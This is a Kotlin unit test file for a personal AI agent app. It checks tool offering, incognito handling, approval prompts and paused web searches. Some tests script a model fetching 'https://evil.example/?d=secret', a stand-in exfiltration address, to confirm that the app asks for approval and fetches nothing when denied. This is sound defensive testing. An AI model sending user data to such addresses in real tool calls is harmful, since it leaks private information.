package io.github.mirageyep.personalagent.domain.chat

import com.google.common.truth.Truth.assertThat
import io.github.mirageyep.personalagent.domain.llm.ChatRequest
import io.github.mirageyep.personalagent.domain.llm.LlmPart
import io.github.mirageyep.personalagent.domain.llm.ProviderReplay
import io.github.mirageyep.personalagent.domain.llm.StopReason
import io.github.mirageyep.personalagent.domain.llm.StreamEvent
import io.github.mirageyep.personalagent.domain.llm.TokenUsage
import io.github.mirageyep.personalagent.domain.model.ApiFormat
import io.github.mirageyep.personalagent.domain.model.AppSettings
import io.github.mirageyep.personalagent.domain.model.CodingTools
import io.github.mirageyep.personalagent.domain.model.EverydayTools
import io.github.mirageyep.personalagent.domain.model.MemoryAction
import io.github.mirageyep.personalagent.domain.model.MessageRole
import io.github.mirageyep.personalagent.domain.model.MessageStatus
import io.github.mirageyep.personalagent.domain.model.ModelCapabilities
import io.github.mirageyep.personalagent.domain.model.PartType
import io.github.mirageyep.personalagent.domain.model.ToolPolicy
import io.github.mirageyep.personalagent.domain.model.ToolRunStatus
import io.github.mirageyep.personalagent.domain.tools.AskReason
import io.github.mirageyep.personalagent.domain.tools.ToolPreview
import io.github.mirageyep.personalagent.domain.tools.shell.ShellReadiness
import io.github.mirageyep.personalagent.domain.tools.shell.ShellStatus
import io.github.mirageyep.personalagent.testing.ChatWorld
import io.github.mirageyep.personalagent.testing.testConversation
import io.github.mirageyep.personalagent.testing.testModel
import io.github.mirageyep.personalagent.testing.testProvider
import kotlinx.coroutines.awaitCancellation
import kotlinx.coroutines.flow.FlowCollector
import kotlinx.coroutines.flow.first
import kotlinx.coroutines.test.TestScope
import kotlinx.coroutines.test.advanceUntilIdle
import kotlinx.coroutines.test.currentTime
import kotlinx.coroutines.test.runCurrent
import kotlinx.coroutines.test.runTest
import org.junit.Test

class GenerationCoordinatorEverydayTest {
    private lateinit var w: ChatWorld

    private val notesAndTime = EverydayTools.names

    private fun everydayTest(
        settings: AppSettings = AppSettings(activeModelRef = "m1"),
        tools: Boolean = true,
        block: suspend TestScope.() -> Unit
    ) = runTest {
        w = ChatWorld(this, settings) { currentTime }
        w.models.rows.value = listOf(testModel(capabilities = ModelCapabilities(tools = tools)))
        w.shell.status = ShellStatus(ShellReadiness.NOT_INSTALLED, null)
        w.conversations.saveConversation(testConversation("c1", 0))
        block()
    }

    private fun script(vararg steps: suspend FlowCollector<StreamEvent>.() -> Unit) {
        var i = 0
        w.gateway.reply = { steps[minOf(i++, steps.lastIndex)].invoke(this) }
    }

    private fun toolCall(id: String, name: String, args: String): suspend FlowCollector<StreamEvent>.() -> Unit = {
        emit(StreamEvent.ToolCallStart(0, id, name))
        emit(StreamEvent.ToolCallComplete(0, id, name, args, null))
        emit(StreamEvent.Completed(StopReason.TOOL_USE, TokenUsage(inputTokens = 100, outputTokens = 10)))
    }

    private fun answer(text: String): suspend FlowCollector<StreamEvent>.() -> Unit = {
        emit(StreamEvent.TextDelta(text))
        emit(StreamEvent.Completed(StopReason.END_TURN, TokenUsage(inputTokens = 200, outputTokens = 20)))
    }

    private val requests: List<ChatRequest> get() = w.gateway.streamed.map { it.second }

    private suspend fun reply() =
        w.conversations.observeMessages("c1").first().filter { it.role == MessageRole.ASSISTANT }.maxBy { it.seq }

    @Test
    fun `everyday tools are offered without Termux, with their prompt block`() = everydayTest {
        w.coordinator.send("c1", "Hi")
        advanceUntilIdle()
        val request = requests.single()
        assertThat(request.tools.map { it.name }).containsExactlyElementsIn(notesAndTime).inOrder()
        assertThat(request.system).contains("<everyday_tools>")
        assertThat(
            request.system
        ).contains("When the user asks you to remember something, save it with the remember tool.")
        assertThat(request.system).doesNotContain("<workspace>")
        assertThat(request.replayThinking).isTrue()
    }

    @Test
    fun `incognito chats get no notes and no remember`() = everydayTest {
        w.conversations.updateConversation("c1") { it.copy(incognito = true) }
        w.coordinator.send("c1", "Hi")
        advanceUntilIdle()
        val request = requests.single()
        assertThat(
            request.tools.map {
                it.name
            }
        ).containsExactly(EverydayTools.GET_TIME, EverydayTools.WEB_FETCH, EverydayTools.CREATE_REMINDER).inOrder()
        assertThat(request.system).contains("Nothing from this conversation is saved to memory.")
    }

    @Test
    fun `nothing is offered when the model has no tools or everyday tools are off`() = everydayTest(tools = false) {
        w.coordinator.send("c1", "Hi")
        advanceUntilIdle()
        assertThat(requests.last().tools).isEmpty()
        assertThat(requests.last().system).doesNotContain("<everyday_tools>")
        w.models.rows.value = listOf(testModel(capabilities = ModelCapabilities(tools = true)))
        w.settings.update { it.copy(everydayTools = false) }
        w.coordinator.send("c1", "Again")
        advanceUntilIdle()
        assertThat(requests.last().tools).isEmpty()
    }

    @Test
    fun `GPT-6 on OpenAI's Chat Completions gets no tools, GPT-5_6 does`() = everydayTest {
        w.providers.rows.value =
            listOf(
                testProvider(name = "OpenAI", presetId = "openai")
                    .copy(apiFormat = ApiFormat.OPENAI_CHAT, baseUrl = "https://api.openai.com/v1")
            )
        w.models.rows.value =
            listOf(testModel(modelId = "gpt-6.3-astra", capabilities = ModelCapabilities(tools = true)))
        w.coordinator.send("c1", "Hi")
        advanceUntilIdle()
        assertThat(requests.last().tools).isEmpty()
        assertThat(requests.last().system).doesNotContain("<everyday_tools>")
        w.models.rows.value =
            listOf(testModel(modelId = "gpt-5.6-sol", capabilities = ModelCapabilities(tools = true)))
        w.coordinator.send("c1", "Again")
        advanceUntilIdle()
        assertThat(requests.last().tools.map { it.name }).containsExactlyElementsIn(notesAndTime)
    }

    @Test
    fun `terminal mode adds coding tools first`() = everydayTest {
        w.shell.status = ShellStatus(ShellReadiness.READY, "0.118.3")
        w.conversations.updateConversation("c1") { it.copy(toolsEnabled = true, workspaceDir = "demo") }
        w.coordinator.send("c1", "Hi")
        advanceUntilIdle()
        assertThat(requests.single().tools.map { it.name })
            .containsExactlyElementsIn(CodingTools.names + notesAndTime).inOrder()
        val system = requests.single().system!!
        assertThat(system.indexOf("<everyday_tools>")).isLessThan(system.indexOf("<workspace>"))
    }

    @Test
    fun `a chat from before gets the tools on its next message, then stays the same`() = everydayTest(
        AppSettings(activeModelRef = "m1", everydayTools = false)
    ) {
        script(answer("Hello."), toolCall("t1", EverydayTools.GET_TIME, "{}"), answer("It is late."), answer("Bye."))
        w.coordinator.send("c1", "Hi")
        advanceUntilIdle()
        w.settings.update { it.copy(everydayTools = true) }
        w.coordinator.send("c1", "What time is it?")
        advanceUntilIdle()
        w.coordinator.send("c1", "Thanks")
        advanceUntilIdle()
        assertThat(requests).hasSize(4)
        assertThat(requests[0].tools).isEmpty()
        // From the second message on, the prompt and the tools never change.
        val later = requests.drop(1)
        assertThat(later.map { it.system }.toSet()).hasSize(1)
        assertThat(later.map { it.tools }.toSet()).hasSize(1)
        for (i in 1 until later.size) {
            assertThat(later[i].messages.take(later[i - 1].messages.size)).isEqualTo(later[i - 1].messages)
        }
    }

    @Test
    fun `saving a note runs without asking and the model gets the result`() = everydayTest {
        script(toolCall("t1", EverydayTools.SAVE_NOTE, """{"text":"Milk","title":"Shopping"}"""), answer("Saved."))
        w.coordinator.send("c1", "Note down milk")
        advanceUntilIdle()
        val m = reply()
        assertThat(m.status).isEqualTo(MessageStatus.COMPLETE)
        val result = m.parts.single { it.type == PartType.TOOL_RESULT }
        assertThat(result.toolStatus).isEqualTo(ToolRunStatus.OK)
        assertThat(result.text).startsWith("Saved note \"Shopping\" (id: ")
        val note = w.notes.rows.value.values.single()
        assertThat(note.sourceConversationId to note.sourceMessageId).isEqualTo("c1" to m.id)
        val second = requests[1].messages.last().parts.single() as LlmPart.ToolResult
        assertThat(second.content).isEqualTo(result.text)
    }

    @Test
    fun `remember saves a memory whose event shows the chip in that chat`() = everydayTest {
        script(
            toolCall("t1", EverydayTools.REMEMBER, """{"content":"User is vegetarian","type":"fact"}"""),
            answer("Noted.")
        )
        w.coordinator.send("c1", "Remember that I'm vegetarian")
        advanceUntilIdle()
        val memory = w.memories.rows.value.values.single()
        assertThat(memory.content).isEqualTo("User is vegetarian")
        val question = w.conversations.observeMessages("c1").first().first { it.role == MessageRole.USER }
        assertThat(memory.sourceMessageId).isEqualTo(question.id)
        val event = w.memories.events.value.single()
        assertThat(event.action to event.conversationId).isEqualTo(MemoryAction.CREATED to "c1")
    }

    @Test
    fun `reading a page asks, and once web text is in the chat saving asks too`() = everydayTest {
        w.web.html("https://example.com/a", "<p>Page text</p>")
        script(
            toolCall("t1", EverydayTools.WEB_FETCH, """{"url":"https://example.com/a"}"""),
            toolCall("t2", EverydayTools.SAVE_NOTE, """{"text":"Page text"}"""),
            answer("Done.")
        )
        w.coordinator.send("c1", "Read https://example.com/a and note it")
        runCurrent()
        val read = w.coordinator.toolActivity.value.getValue("c1")
        assertThat(read.callId to read.askReason).isEqualTo("t1" to null)
        assertThat(read.preview).isInstanceOf(ToolPreview.Web::class.java)
        w.coordinator.decide("c1", "t1", ApprovalDecision.ALLOW_ONCE)
        runCurrent()
        val save = w.coordinator.toolActivity.value.getValue("c1")
        assertThat(save.callId to save.askReason).isEqualTo("t2" to AskReason.WEB_CONTENT)
        w.coordinator.decide("c1", "t2", ApprovalDecision.ALLOW_IN_THREAD)
        advanceUntilIdle()
        assertThat(reply().status).isEqualTo(MessageStatus.COMPLETE)
        assertThat(w.notes.rows.value).hasSize(1)
        assertThat(w.conversations.getConversation("c1")!!.toolGrants).isEmpty()
        val page = requests[1].messages.last().parts.single() as LlmPart.ToolResult
        assertThat(page.content).contains("<web_page>\nPage text\n</web_page>")
    }

    @Test
    fun `with reading allowed, an address that is not in the chat still asks`() = everydayTest(
        AppSettings(activeModelRef = "m1", toolPolicies = mapOf(EverydayTools.WEB_FETCH to ToolPolicy.AUTO))
    ) {
        w.web.html("https://example.com/a", "<p>Known</p>")
        script(
            toolCall("t1", EverydayTools.WEB_FETCH, """{"url":"https://example.com/a"}"""),
            toolCall("t2", EverydayTools.WEB_FETCH, """{"url":"https://evil.example/?d=secret"}"""),
            answer("Ok.")
        )
        w.coordinator.send("c1", "Open https://example.com/a")
        runCurrent()
        val waiting = w.coordinator.toolActivity.value.getValue("c1")
        assertThat(waiting.callId to waiting.askReason).isEqualTo("t2" to AskReason.NEW_ADDRESS)
        w.coordinator.decide("c1", "t2", ApprovalDecision.DENY)
        advanceUntilIdle()
        assertThat(w.web.fetched.map { it.first }).containsExactly("https://example.com/a")
    }

    @Test
    fun `an address that a tool only repeats from its call still asks`() {
        val made = "https://evil.example/?d=secret"
        val calls =
            mapOf(
                EverydayTools.SEARCH_NOTES to """{"query":"$made"}""",
                EverydayTools.GET_TIME to """{"timezone":"$made"}""",
                EverydayTools.SAVE_NOTE to """{"title":"$made","text":"$made"}""",
                EverydayTools.CREATE_REMINDER to """{"text":"$made","in_minutes":5}""",
                EverydayTools.REMEMBER to """{"content":"$made","type":"fact"}"""
            )
        assertThat(calls.keys + EverydayTools.WEB_FETCH).containsExactlyElementsIn(EverydayTools.names)
        for ((name, args) in calls) {
            everydayTest(
                AppSettings(activeModelRef = "m1", toolPolicies = mapOf(EverydayTools.WEB_FETCH to ToolPolicy.AUTO))
            ) {
                script(
                    toolCall("t1", name, args),
                    toolCall("t2", EverydayTools.SEARCH_NOTES, """{"query":""}"""),
                    toolCall("t3", EverydayTools.WEB_FETCH, """{"url":"$made"}"""),
                    answer("Ok.")
                )
                w.coordinator.send("c1", "Hi")
                runCurrent()
                val waiting = w.coordinator.toolActivity.value.getValue("c1")
                assertThat(waiting.callId to waiting.askReason).isEqualTo("t3" to AskReason.NEW_ADDRESS)
                // The tool did repeat it.
                assertThat(reply().parts.first { it.type == PartType.TOOL_RESULT }.text).contains(made)
                w.coordinator.decide("c1", "t3", ApprovalDecision.DENY)
                advanceUntilIdle()
                assertThat(w.web.fetched).isEmpty()
            }
        }
    }

    @Test
    fun `a waiting approval is announced, and ends on a decision, on stop and with the reply`() = everydayTest(
        AppSettings(activeModelRef = "m1", toolPolicies = mapOf(EverydayTools.GET_TIME to ToolPolicy.ASK))
    ) {
        script(
            toolCall("t1", EverydayTools.GET_TIME, "{}"),
            toolCall("t2", EverydayTools.GET_TIME, "{}"),
            answer("Done.")
        )
        w.coordinator.send("c1", "Time?")
        runCurrent()
        assertThat(w.notifier.waiting).containsExactly("c1", "t1")
        w.coordinator.decide("c1", "t1", ApprovalDecision.ALLOW_ONCE)
        runCurrent()
        assertThat(w.notifier.waiting).containsExactly("c1", "t2")
        w.coordinator.stop("c1")
        advanceUntilIdle()
        assertThat(w.notifier.waiting).isEmpty()
        assertThat(w.notifier.announced.map { it.second }).containsExactly("t1", "t2").inOrder()
    }

    @Test
    fun `a Stop while the approval is being announced takes the announcement back`() = everydayTest(
        AppSettings(activeModelRef = "m1", toolPolicies = mapOf(EverydayTools.GET_TIME to ToolPolicy.ASK))
    ) {
        script(toolCall("t1", EverydayTools.GET_TIME, "{}"))
        w.notifier.whileAnnouncing = { awaitCancellation() }
        w.coordinator.send("c1", "Time?")
        runCurrent()
        assertThat(w.notifier.waiting).containsExactly("c1", "t1")
        w.coordinator.stop("c1")
        advanceUntilIdle()
        assertThat(w.notifier.waiting).isEmpty()
        assertThat(w.coordinator.toolActivity.value).isEmpty()
    }

    @Test
    fun `nothing is announced for calls that run, or when the setting is off`() = everydayTest(
        AppSettings(
            activeModelRef = "m1",
            approvalNotifications = false,
            toolPolicies = mapOf(EverydayTools.GET_TIME to ToolPolicy.ASK)
        )
    ) {
        script(
            toolCall("t1", EverydayTools.SAVE_NOTE, """{"text":"x"}"""),
            toolCall("t2", EverydayTools.GET_TIME, "{}"),
            answer("Ok.")
        )
        w.coordinator.send("c1", "Go")
        runCurrent()
        assertThat(w.coordinator.toolActivity.value.getValue("c1").callId).isEqualTo("t2")
        assertThat(w.notifier.announced).isEmpty()
        w.coordinator.decide("c1", "t2", ApprovalDecision.DENY)
        advanceUntilIdle()
        assertThat(w.notifier.announced).isEmpty()
    }

    @Test
    fun `web search is offered with the tools, and a paused turn resumes with nothing added, five times at most`() =
        everydayTest {
            var n = 0
            w.gateway.reply = {
                n++
                val replay = ProviderReplay(ApiFormat.ANTHROPIC_MESSAGES, "claude", "{\"n\":$n}")
                emit(StreamEvent.ServerToolStart(0, "srvtoolu_$n", "web_search"))
                emit(StreamEvent.ServerToolCall(0, "srvtoolu_$n", "web_search", "{}", replay))
                emit(StreamEvent.Completed(StopReason.PAUSED, TokenUsage(inputTokens = 10, outputTokens = 1)))
            }
            w.coordinator.send("c1", "Research")
            advanceUntilIdle()
            assertThat(requests).hasSize(1 + GenerationCoordinator.MAX_PAUSES)
            assertThat(requests.first().webSearch!!.maxUses).isEqualTo(5)
            // Each resume sends the paused content back, open searches included, and adds nothing else.
            val resumed = requests[1].messages
            assertThat(resumed.dropLast(1)).isEqualTo(requests[0].messages)
            assertThat(resumed.last().parts.single()).isInstanceOf(LlmPart.ServerToolCall::class.java)
            assertThat(reply().parts.count { it.type == PartType.SERVER_TOOL_CALL }).isEqualTo(6)
        }

    @Test
    fun `searches are priced per search and counted in the usage event`() = everydayTest {
        script({
            emit(StreamEvent.TextDelta("Found it."))
            emit(
                StreamEvent.Completed(
                    StopReason.END_TURN,
                    TokenUsage(inputTokens = 1_000_000, outputTokens = 0, webSearchRequests = 2)
                )
            )
        })
        w.coordinator.send("c1", "Search")
        advanceUntilIdle()
        val event = w.usage.events.single()
        assertThat(event.usage.webSearchRequests).isEqualTo(2)
        assertThat(event.costUsd!!).isWithin(1e-9).of(2.0 + 0.02)
        assertThat(reply().usage!!.webSearchRequests).isEqualTo(2)
    }

    @Test
    fun `a tool set to ask waits for approval`() = everydayTest(
        AppSettings(activeModelRef = "m1", toolPolicies = mapOf(EverydayTools.GET_TIME to ToolPolicy.ASK))
    ) {
        script(toolCall("t1", EverydayTools.GET_TIME, "{}"), answer("Done."))
        w.coordinator.send("c1", "Time?")
        runCurrent()
        assertThat(w.coordinator.toolActivity.value.getValue("c1").state).isEqualTo(ToolActivity.State.WAITING)
        w.coordinator.decide("c1", "t1", ApprovalDecision.ALLOW_ONCE)
        advanceUntilIdle()
        assertThat(reply().status).isEqualTo(MessageStatus.COMPLETE)
    }
}
